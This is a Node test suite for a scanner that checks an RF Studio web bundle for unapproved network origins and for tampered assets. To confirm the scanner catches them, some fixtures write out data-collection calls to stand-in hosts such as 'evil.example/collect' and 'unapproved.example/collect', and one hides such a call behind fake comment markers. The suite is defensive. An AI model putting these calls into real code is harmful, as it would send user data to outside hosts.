import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, test } from "node:test";
import {
  scanProductionBundle,
  validateProductionBundleOriginEvidence,
} from "./check-production-bundle-origins.mjs";

function bundleFixture(files) {
  const root = mkdtempSync(join(tmpdir(), "rfstudio-origin-bundle-"));
  for (const [name, content] of Object.entries(files)) {
    const path = join(root, name);
    mkdirSync(join(path, ".."), { recursive: true });
    writeFileSync(path, content);
  }
  return root;
}

test("ignores bracketed single-placeholder URL parse probes (zod IPv6 validators)", () => {
  const root = bundleFixture({
    "assets/index.js": 'const probe = (s) => new URL(`http://[${s}]`); probe("::1");',
  });
  assert.doesNotThrow(() => scanProductionBundle(root));
});

test("still fails a template reference carrying concrete origin characters", () => {
  const root = bundleFixture({
    "assets/index.js": "fetch(`http://[${s}]evil.example/collect`);",
  });
  assert.throws(() => scanProductionBundle(root), /Production bundle origin policy failed/);
});

test("permits the exact Copernicus datum citation without permitting its host as a data service", () => {
  const citation =
    "https://dataspace.copernicus.eu/sites/default/files/media/files/2024-06/geo1988-copernicusdem-spe-002_producthandbook_i5.0.pdf";
  assert.doesNotThrow(() =>
    scanProductionBundle(
      bundleFixture({ "assets/index.js": `const datumSource = "${citation}";` }),
    ),
  );
  assert.throws(
    () =>
      scanProductionBundle(
        bundleFixture({ "assets/index.js": 'fetch("https://dataspace.copernicus.eu/raster");' }),
      ),
    /Production bundle origin policy failed/,
  );
});

const temporaryDirectories = [];
after(() => {
  for (const path of temporaryDirectories) rmSync(path, { recursive: true, force: true });
});

test("production bundle inventory covers non-text assets so a font swap breaks the digest", () => {
  const root = mkdtempSync(join(tmpdir(), "rfstudio-full-inventory-bundle-"));
  temporaryDirectories.push(root);
  writeFileSync(join(root, "index.html"), "<!doctype html><title>Ayrical RF Studio</title>");
  mkdirSync(join(root, "assets"));
  writeFileSync(join(root, "assets/numbers.woff2"), Buffer.from([0x77, 0x4f, 0x46, 0x32, 1, 2, 3]));
  const evidence = scanProductionBundle(root);
  assert.ok(evidence.assets.some((asset) => asset.path === "assets/numbers.woff2"));
  assert.doesNotThrow(() => validateProductionBundleOriginEvidence(evidence, root));
  // Same-length replacement: size-only accounting would miss this.
  writeFileSync(join(root, "assets/numbers.woff2"), Buffer.from([0x77, 0x4f, 0x46, 0x32, 9, 9, 9]));
  assert.throws(
    () => validateProductionBundleOriginEvidence(evidence, root),
    /does not match the supplied executable assets/,
  );
});

// macOS and Windows production jobs rebuild web assets on the credentialed signing
// runner. Without byte equality against the reviewed candidate, a poisoned rebuild
// would be faithfully recorded in its own evidence, signed, and attested.

test("production bundle origin scan permits inert schemas and rejects demo services", () => {
  const root = mkdtempSync(join(tmpdir(), "rfstudio-production-bundle-"));
  temporaryDirectories.push(root);
  writeFileSync(
    join(root, "app.js"),
    'const schema = "http://www.w3.org/2000/svg"; fetch("https://tnmaccess.nationalmap.gov/api/v1/products");',
  );
  const evidence = scanProductionBundle(root);
  assert.doesNotThrow(() => validateProductionBundleOriginEvidence(evidence, root));
  writeFileSync(join(root, "app.js"), 'const schema = "http://www.w3.org/2000/svg";');
  assert.throws(
    () => validateProductionBundleOriginEvidence(evidence, root),
    /does not match the supplied executable assets/,
  );
  writeFileSync(join(root, "app.js"), 'fetch("https://demotiles.maplibre.org/style.json")');
  assert.throws(() => scanProductionBundle(root), /demotiles\.maplibre\.org/);
  writeFileSync(join(root, "app.js"), 'window.location.href="https://unapproved.example/path"');
  assert.throws(() => scanProductionBundle(root), /unapproved operational origin/);
  writeFileSync(join(root, "app.js"), 'const metadata={url:"https://unapproved.example/path"}');
  assert.throws(() => scanProductionBundle(root), /unapproved operational origin/);
});

test("production bundle origin scan permits only the exact inert Google KML extension namespace", () => {
  const root = mkdtempSync(join(tmpdir(), "rfstudio-kml-schema-bundle-"));
  temporaryDirectories.push(root);
  writeFileSync(
    join(root, "app.js"),
    'const kmlExtensionSchema = "http://www.google.com/kml/ext/2.2";',
  );
  const evidence = scanProductionBundle(root);
  assert.deepEqual(evidence.inertReferences, [
    {
      reference: "http://www.google.com/kml/ext/2.2",
      classification: "schema-identifier",
    },
  ]);

  writeFileSync(join(root, "app.js"), 'const operationalGoogleUrl = "http://www.google.com/maps";');
  assert.throws(() => scanProductionBundle(root), /unapproved operational origin/u);
});

test("production bundle origin scan permits only the audited ITM repository provenance URL", () => {
  const root = mkdtempSync(join(tmpdir(), "rfstudio-itm-provenance-"));
  temporaryDirectories.push(root);
  writeFileSync(join(root, "app.js"), 'const sourceRepository = "https://github.com/NTIA/itm";');
  const evidence = scanProductionBundle(root);
  assert.deepEqual(evidence.inertReferences, [
    {
      reference: "https://github.com/NTIA/itm",
      classification: "informational-metadata",
    },
  ]);
  writeFileSync(join(root, "app.js"), 'fetch("https://github.com/NTIA/itm/issues")');
  assert.throws(() => scanProductionBundle(root), /unapproved operational origin/);
});

test("origin scanning catches WebSocket, escaped, split, and constant-template references", () => {
  const root = mkdtempSync(join(tmpdir(), "rfstudio-origin-literals-"));
  temporaryDirectories.push(root);
  for (const source of [
    'new WebSocket("wss://socket.example.test/live")',
    'fetch("https:\\/\\/escaped.example.test/api")',
    `fetch("https://" + 'split.example.test/api')`,
    "fetch(`https://$" + '{"template.example.test"}/api`)',
  ]) {
    writeFileSync(join(root, "app.js"), source);
    assert.throws(() => scanProductionBundle(root), /unapproved operational origin/);
  }
  writeFileSync(
    join(root, "app.js"),
    'const protocol = "https"; const host = getHost(); fetch(protocol + "://" + host);',
  );
  assert.doesNotThrow(() => scanProductionBundle(root));
});

test("parser bases remain inert without permitting requests to localhost or the reserved origin", () => {
  assert.doesNotThrow(() =>
    scanProductionBundle(
      bundleFixture({
        "assets/app.js": `const p=new URL(path,"https://studio.invalid");if(p.origin==="https://studio.invalid")return p.pathname;`,
      }),
    ),
  );
  assert.doesNotThrow(() =>
    scanProductionBundle(
      bundleFixture({
        "assets/app.js": `let base="http://localhost";if(win)base=win.location.origin;assert(base,"No window.location.(origin|href) available to create URL");new URL(path,base);`,
      }),
    ),
  );
  for (const origin of [
    "http://localhost",
    "https://studio.invalid",
    "https://telemetry.example.invalid",
  ]) {
    assert.throws(
      () => scanProductionBundle(bundleFixture({ "assets/app.js": `fetch("${origin}")` })),
      /unapproved operational origin/,
    );
  }
});
test("GeoTIFF diagnostic and bundled pako license references do not authorize GitHub requests", () => {
  assert.doesNotThrow(() =>
    scanProductionBundle(
      bundleFixture({
        "assets/app.js":
          'throw new Error("Please report if you get this message to https://github.com/geotiffjs/geotiff.js/issues");/*! pako 2.0.4 https://github.com/nodeca/pako @license (MIT AND Zlib) */',
      }),
    ),
  );
  assert.throws(
    () =>
      scanProductionBundle(
        bundleFixture({
          "assets/app.js": 'fetch("https://github.com/geotiffjs/geotiff.js/issues")',
        }),
      ),
    /unapproved operational origin/,
  );
});

test("a quoted comment opener cannot borrow a later license marker to bless executable network code", () => {
  assert.throws(
    () =>
      scanProductionBundle(
        bundleFixture({
          "assets/app.js":
            'const text="/*";fetch("https://unapproved.example/collect");const marker="@license */";',
        }),
      ),
    /unapproved operational origin/,
  );
});
